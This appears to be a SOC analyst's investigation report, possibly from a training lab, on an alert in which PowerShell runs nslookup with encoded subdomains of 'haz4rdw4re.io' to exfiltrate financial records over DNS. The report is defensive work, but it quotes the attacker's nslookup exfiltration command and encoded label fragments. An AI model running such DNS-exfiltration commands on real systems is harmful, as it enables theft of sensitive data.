# Alert 1032 – Suspicious Parent Child Relationship

## 1. Alert Overview

| Field | Details |
|---|---|
| Alert ID | 1032 |
| Alert Name | Suspicious Parent Child Relationship |
| Severity | High |
| Category | Process |
| Alert Status | Awaiting Investigation / Pending Containment |
| Alert Time | Dec 3rd 2026 at 06:57 |
| Event Timestamp | 12/03/2026 06:55:39.923 |
| Data Source | Sysmon |
| Event ID | 1 – Process Create |
| Host | `win-3450` |
| User | `michael.ascot` |
| Process | `nslookup.exe` |
| Process PID | `4752` |
| Parent Process | `powershell.exe` |
| Parent PID | `3728` |
| Destination Domain | `haz4rdw4re.io` |

## 2. Alert Description

The alert detected an unusual parent-child process relationship in which `powershell.exe` launched `nslookup.exe`.

The process command line contains an encoded-looking subdomain of `haz4rdw4re.io`:

```cmd
"C:\Windows\system32\nslookup.exe" 8KKEotTs0rSSzJzM8zMjAy1isoKKkA.haz4rdw4re.io
```

The process was executed from:

```text
C:\Users\michael.ascot\downloads\exfiltration\
```

Although `nslookup.exe` is a legitimate Windows DNS utility, its repeated execution by PowerShell with changing encoded-looking subdomains is suspicious. This activity is particularly concerning when correlated with previous alerts involving PowerView-related activity, access to a sensitive financial records share, and local data staging.

## 3. Initial Triage

**Initial Observations:**

- PowerShell PID `3728` launched `nslookup.exe` PID `4752`.
- The command-line argument contains a changing subdomain of `haz4rdw4re.io`.
- The DNS label `8KKEotTs0rSSzJzM8zMjAy1isoKKkA` appears encoded or obfuscated; its encoding format has not been verified.
- The working directory explicitly references an `exfiltration` folder.
- Multiple similar `nslookup.exe` executions were detected in related alerts.
- The activity correlates with previous PowerView-related file creation, financial-share access, and Robocopy staging.

**Entities Identified:**

| Entity Type | Value | Description |
|---|---|---|
| Host | `win-3450` | Endpoint where the suspicious process was created |
| User | `michael.ascot` | Associated user account |
| Parent Process | `powershell.exe` | Process responsible for launching the DNS utility |
| Parent PID | `3728` | PowerShell process identifier |
| Child Process | `nslookup.exe` | DNS query utility |
| Child PID | `4752` | Process identifier for this alert |
| Domain | `haz4rdw4re.io` | Domain used in the DNS query |
| DNS Label | `8KKEotTs0rSSzJzM8zMjAy1isoKKkA` | Encoded-looking subdomain label |
| Working Directory | `C:\Users\michael.ascot\downloads\exfiltration\` | Directory associated with the suspicious activity |

## 4. SIEM Investigation

**Investigation Objective:**

Determine whether the PowerShell-launched DNS query is part of the suspected DNS-based data exfiltration sequence and identify whether staged sensitive information was transferred outside the environment.

**Suggested SIEM Queries (Splunk SPL):**

**Query 1 – Investigate the specific process execution**

```spl
index=* host.name="win-3450" event.code=1
process.name="nslookup.exe"
process.pid=4752
| table @timestamp host.name user.name process.name process.pid
        process.parent.name process.parent.pid process.command_line
        process.working_directory
```

**Query 2 – Identify all DNS utility executions from the same parent process**

```spl
index=* host.name="win-3450" event.code=1
process.name="nslookup.exe"
process.parent.pid=3728
| table @timestamp process.name process.pid
        process.parent.name process.parent.pid
        process.command_line process.working_directory
| sort @timestamp
```

**Query 3 – Search for activity involving the suspicious domain**

```spl
index=* "haz4rdw4re.io"
| table _time host.name process.name process.command_line
        dns.question.name source.ip destination.ip
| sort _time
```

**Query 4 – Investigate the parent PowerShell process**

```spl
index=* host.name="win-3450"
process.name="powershell.exe"
process.pid=3728
| table _time user.name process.pid process.parent.name
        process.command_line process.working_directory
```

**Query Explanation:**

- Query 1 retrieves the process creation event for `nslookup.exe` PID `4752`.
- Query 2 identifies other DNS utility executions associated with PowerShell PID `3728`.
- Query 3 searches available telemetry for communications involving `haz4rdw4re.io`.
- Query 4 investigates the parent PowerShell process and its execution details.

*Note: These are proposed investigation queries, not confirmed executed searches. Field names and index patterns may need adjustment to match the available Splunk data.*

**Findings:**

- Sysmon Event ID 1 confirms that PowerShell launched `nslookup.exe` with a command-line argument containing an encoded-looking subdomain.
- The child process PID is `4752`, while the parent PowerShell PID is `3728`.
- The working directory matches the exfiltration-themed directory identified in previous alerts.
- The DNS label differs from the labels reported in earlier alerts, supporting the pattern of repeated queries with changing subdomains.
- The event contributes to the suspected DNS-based exfiltration sequence.
- Process creation alone does not establish whether the DNS request resolved successfully or whether data was received externally.

**Relevant Log Events:**

| Timestamp | Event Type | Source | Description |
|---|---|---|---|
| 12/03/2026 06:55:39.923 | Process Create | Sysmon EID 1 | PowerShell PID `3728` launched `nslookup.exe` PID `4752` with an encoded-looking DNS label |
| 12/03/2026 06:55:39.923 | Related Process Activity | Sysmon EID 1 | Other `nslookup.exe` executions were reported under the same PowerShell parent PID in Alerts 1025–1031 |

## 5. IOC Analysis

**Indicators Identified:**

| Indicator Type | Indicator | Analysis / Reputation |
|---|---|---|
| Domain | `haz4rdw4re.io` | Suspicious domain associated with repeated encoded-looking DNS queries |
| Process | `nslookup.exe` | Legitimate Windows utility used in a suspicious execution context |
| Parent Process | `powershell.exe` | Launched multiple DNS utility processes |
| Parent PID | `3728` | Shared parent process across related alerts |
| Child PID | `4752` | Process identifier associated with Alert 1032 |
| Directory | `C:\Users\michael.ascot\downloads\exfiltration\` | Suspicious local working directory |
| DNS Label | `8KKEotTs0rSSzJzM8zMjAy1isoKKkA` | Encoded-looking subdomain; encoding and payload not verified |

**TryDetectThis Analysis:**

- Indicator: `haz4rdw4re.io`
- Threat Score: Not provided
- Verdict: Not independently verified
- Additional Details: The domain is suspicious based on its repeated use in the observed DNS-query sequence. No external reputation result was supplied.

**IOC Analysis Summary:**

The DNS label `8KKEotTs0rSSzJzM8zMjAy1isoKKkA` appears encoded or obfuscated, but its encoding format and contents have not been established.

The repeated use of different labels under `haz4rdw4re.io`, combined with the PowerShell parent process and exfiltration-themed working directory, is consistent with suspected DNS tunneling or data exfiltration.

The domain and associated endpoint activity should be investigated as potential indicators of compromise.

## 6. Attack Timeline

| Time | Event | Description |
|---|---|---|
| 12/03/2026 06:51:59.923 | PowerView-related file creation – Alert 1020 | PowerShell-related file creation was detected in the user's Downloads directory. |
| 12/03/2026 06:53:54.923 | Network drive mapping – Alert 1022 | PowerShell launched `net.exe` to map the financial records share to drive `Z:`. |
| 12/03/2026 06:54:41.923 | Data staging – Alert 1023 | PowerShell launched Robocopy to copy contents from `Z:` into the local `exfiltration` directory. |
| 12/03/2026 06:54:52.923 | Network drive disconnection – Alert 1024 | The mapped `Z:` drive was disconnected. |
| 12/03/2026 06:55:39.923 | DNS query activity – Alerts 1025–1032 | Multiple `nslookup.exe` processes were launched by PowerShell PID `3728` with changing encoded-looking subdomains of `haz4rdw4re.io`. |
| 12/03/2026 06:55:39.923 | Alert 1032 | `nslookup.exe` PID `4752` executed with the DNS label `8KKEotTs0rSSzJzM8zMjAy1isoKKkA.haz4rdw4re.io`. |

*Note: The supplied Sysmon timestamps for Alerts 1025–1032 are identical. The exact execution order of these processes cannot be established from the timestamps alone.*

## 7. Investigation Findings

**Summary of Findings:**

- PowerShell PID `3728` launched another instance of `nslookup.exe`, identified by PID `4752`.
- The DNS query used a changing encoded-looking subdomain of `haz4rdw4re.io`.
- The command was executed from the local `exfiltration` directory.
- The event follows the repeated DNS-query pattern observed in previous alerts.
- Earlier alerts identify suspicious PowerView-related activity, network-share mapping, and Robocopy staging.
- The combined activity strongly suggests an attempted DNS-based data exfiltration operation.
- Successful transmission and the exact contents of any transferred data remain unverified.

**Affected Entities:**

| Entity | Details |
|---|---|
| Endpoint | `win-3450` |
| User Account | `michael.ascot` |
| Parent Process | `powershell.exe` – PID `3728` |
| Child Process | `nslookup.exe` – PID `4752` |
| Destination Domain | `haz4rdw4re.io` |
| Working Directory | `C:\Users\michael.ascot\downloads\exfiltration\` |
| Network Share | `\\FILESRV-01\SSF-FinancialRecords` |
| Related Alerts | 1020, 1022–1031 |

**Attacker's Objectives:**

The suspected objective is to collect sensitive financial records from the network share, stage the files locally, and transfer information outside the environment through DNS queries.

The changing encoded-looking DNS labels may represent fragments of data being transmitted through DNS requests. This behavior could be intended to conceal the transfer or bypass conventional network monitoring controls.

The exact payload and successful external receipt must be confirmed through DNS logs, network captures, and analysis of the staged files.

## 8. Alert Classification

**Classification:** TRUE POSITIVE

**Reason for Classification:**

This alert is classified as a True Positive because PowerShell PID `3728` launched `nslookup.exe` PID `4752` with an encoded-looking subdomain of `haz4rdw4re.io`.

The execution pattern matches the repeated DNS-query activity identified in previous alerts. The exfiltration-themed working directory and correlation with suspicious network-share access and local file staging further support the malicious context.

The combined evidence is consistent with attempted DNS-based data exfiltration rather than ordinary DNS troubleshooting.

## 9. Escalation Decision

**Escalation Required:** YES

**Reason:**

The alert is part of a high-priority incident involving suspected collection and exfiltration of sensitive financial information.

Repeated DNS queries containing changing encoded-looking labels, combined with the earlier network-share access and Robocopy staging activity, indicate a potential data breach.

Immediate containment and forensic investigation are required to determine the scope of the suspected data transfer and identify any additional compromised systems.

## 10. Recommended Remediation Actions

1. **Isolate the affected endpoint:** Immediately isolate `win-3450` from the network while preserving forensic evidence.
2. **Block suspicious infrastructure:** Block and investigate `haz4rdw4re.io` and related indicators at DNS, firewall, and proxy layers.
3. **Preserve forensic evidence:** Collect Sysmon, PowerShell, Windows Security, DNS, firewall, and proxy logs.
4. **Investigate staged files:** Examine `C:\Users\michael.ascot\downloads\exfiltration\` and identify all files copied or accessed.
5. **Analyze DNS payloads:** Recover complete DNS query logs and investigate whether the encoded-looking labels contain sensitive information.
6. **Review network-share activity:** Audit access to `\\FILESRV-01\SSF-FinancialRecords` and identify potentially exposed files.
7. **Investigate PowerShell execution:** Examine PID `3728`, command history, scripts, and related process activity.
8. **Search for additional affected systems:** Identify other endpoints communicating with `haz4rdw4re.io`.
9. **Secure user credentials:** Reset credentials associated with `michael.ascot` if compromise or credential exposure is suspected.
10. **Conduct a broader compromise assessment:** Investigate persistence, privilege escalation, lateral movement, and additional malicious tools.

## 11. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Relevance |
|---|---|---|---|
| Execution | T1059.001 | PowerShell | PowerShell PID `3728` launched the suspicious DNS utility. |
| Command and Control | T1071.004 | Application Layer Protocol: DNS | DNS queries containing changing encoded-looking subdomains were observed. |
| Exfiltration | T1048.003 | Exfiltration Over Unencrypted Non-C2 Protocol | Potentially applicable if DNS is confirmed to have transferred data outside an established C2 channel. |
| Exfiltration | T1041 | Exfiltration Over C2 Channel | Conditional mapping if the DNS activity is confirmed to be part of an established C2 channel. |
| Command and Control | T1572 | Protocol Tunneling | Conditional mapping if DNS tunneling is confirmed through network traffic analysis. |
| Collection | T1039 | Data from Network Shared Drive | Relevant to the preceding access to the financial records network share. |
| Collection | T1074.001 | Local Data Staging | Relevant to the preceding Robocopy activity and local exfiltration directory. |

## 12. Final Case Report

**Time of Activity:**

12/03/2026 06:55:39.923

**List of Affected Entities:**

- Host: `win-3450`
- User: `michael.ascot`
- Parent Process: `powershell.exe` (PID `3728`)
- Child Process: `nslookup.exe` (PID `4752`)
- Destination Domain: `haz4rdw4re.io`
- Working Directory: `C:\Users\michael.ascot\downloads\exfiltration\`
- Related Network Share: `\\FILESRV-01\SSF-FinancialRecords`
- Related Alerts: 1020, 1022, 1023, 1024, 1025, 1026, 1027, 1028, 1029, 1030, and 1031

**Reason for Classification:**

The alert is classified as a True Positive because PowerShell launched another `nslookup.exe` process with an encoded-looking DNS query directed at `haz4rdw4re.io`.

The event follows the same suspicious execution pattern identified in previous alerts. Its correlation with sensitive network-share access and local file staging provides additional evidence of attempted DNS-based data exfiltration.

**Reason for Escalation:**

The activity indicates a likely attempt to transfer sensitive information outside the organization's environment through DNS. The potential exposure of financial records makes this a high-priority security incident requiring immediate containment and forensic investigation.

**Recommended Remediation Actions:**

- Isolate `win-3450`.
- Block and investigate `haz4rdw4re.io`.
- Preserve endpoint and network forensic evidence.
- Investigate the staged files and determine their contents.
- Analyze DNS logs to reconstruct the suspected transfer.
- Review financial-share access logs.
- Investigate PowerShell PID `3728` and its execution history.
- Search the environment for other systems communicating with the suspicious domain.
- Reset affected credentials if compromise is confirmed or suspected.
- Assess the environment for persistence and lateral movement.

**List of Attack Indicators:**

- **IP Addresses:** Not provided.
- **Domains:** `haz4rdw4re.io`
- **URLs:** Not provided.
- **File Names:** PowerView-related file (exact filename/path requires verification); staged files not individually identified.
- **File Hashes:** Not provided.
- **Processes:** `powershell.exe`, `nslookup.exe`
- **Process IDs:** PowerShell PID `3728`; `nslookup.exe` PID `4752`
- **Working Directory:** `C:\Users\michael.ascot\downloads\exfiltration\`
- **DNS Query Label:** `8KKEotTs0rSSzJzM8zMjAy1isoKKkA`
- **Related DNS Labels:** `UEsDB...`, `8AAAAbAAAAQ2xpZW50UG9ydGZvbGlv...`, `U3VtbWFyeS...`, `AFBLAw...`, `AdAAAAHQAAAEludmVzdG9yUHJlc2Vu...`, `VEhNez...`, `RmYj...`, and `dGF0aW9uMjAyMy5wcHR...`
- **Related Network Share:** `\\FILESRV-01\SSF-FinancialRecords`

## 13. Alert Resolution

| Field | Result |
|---|---|
| Final Classification | TRUE POSITIVE |
| Escalation | Yes |
| Case Report Submitted | Yes |
| Endpoint Containment | Recommended – confirmation pending |
| Domain Blocking | Recommended – confirmation pending |
| Data Exfiltration | Suspected – successful transfer not independently confirmed |
| Alert Closed | No – pending containment and forensic investigation |

**Investigation Conclusion:**

Alert 1032 identifies another suspicious execution of `nslookup.exe` by PowerShell PID `3728` on endpoint `win-3450`. The command contains the encoded-looking DNS label `8KKEotTs0rSSzJzM8zMjAy1isoKKkA`, directed at `haz4rdw4re.io`, and the process was executed from the local `exfiltration` directory.

When correlated with Alerts 1020 and 1022–1031, this event contributes to a broader attack sequence involving suspicious PowerView-related activity, access to the `SSF-FinancialRecords` network share, local data staging through Robocopy, and repeated DNS queries containing changing encoded-looking strings.

The overall behavior strongly indicates an attempted DNS-based data exfiltration operation. The alert is therefore classified as a **TRUE POSITIVE** and requires escalation.

Immediate containment and forensic investigation are recommended. The incident should remain open until the organization determines what data was staged, whether any information was successfully transferred, and whether additional systems or accounts were compromised.